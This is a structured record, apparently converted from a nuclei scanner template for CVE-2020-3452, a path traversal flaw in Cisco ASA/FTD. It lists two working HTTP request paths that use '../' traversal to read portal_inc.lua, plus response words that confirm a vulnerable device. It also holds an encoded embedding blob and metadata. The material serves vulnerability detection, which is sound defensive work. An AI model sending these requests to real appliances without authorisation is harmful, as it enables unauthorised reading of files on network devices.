# Slot: abc11d2d112eabf3
## Domain
security/nuclei/high

## Invariant
Cisco Adaptive Security Appliance (ASA)/Firepower Threat Defense (FTD) - Local File Inclusion

## Context
tags: cve, cve2020, lfi, kev, packetstorm, cisco, vkev, vuln
cwe: CWE-22, CWE-20
provenance: nuclei-templates/http/cves/2020/CVE-2020-3452.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua&default-language&lang=../', '{{BaseURL}}/+CSCOT+/oem-customization?app=AnyConnect&type=oem&platform=..&resource-type=..&name=%2bCSCOE%2b/portal_inc.lua']

## Gate
- word part=body values=['INTERNAL_PASSWORD_ENABLED', 'CONF_VIRTUAL_KEYBOARD'] cond=and

## Embedding
4u0C+xj2ChLw/wr/D/f+CgX3BAQVART8/v//+/nHAPcE+AQC9Aj5DQIh//H17wUADfoj+QMR+PUeBQUTBRHLHA0KCPX07+wL+hcMEvsD+u34DPb9+wcMESQE7/oa8ujsFPPzf+3t7vIe/v7tCgQNDwTzDOgGAgALE/4X7Qf4/x8CGvUBDwIUBPz8BgoIBAHzBxXeFfzxCg7t/vwOHAoF/A73+jHr1fkQAvH28gPz5/r9Cv8T7/IGCQAG8wf5D+EB8P4GBPzuCdckAgQK1QDy3Oz2APsIBuMG9iEP+AsZ/pEA/Pb18gAE7QMQE/3r+P0W6+obAQft/AsNKPgP6AUSAuUQ9v8VAQr4/PvZGuoCAgL//wb//Rny8/QFAgUL/fgV+fj/Guv4GwYBBA3vAwb+FgAR9fgM/QYX//ns+AQSBZsDCwDy/Ajv3gv0D/EC/BMf+hXi8ww8AAQB9Av2C/sG/wUNBxgECOn0Ev35BvD26PbzDfX6+xkLCOnqBRYECgr9

## Metadata
- source: marked
- severity: high
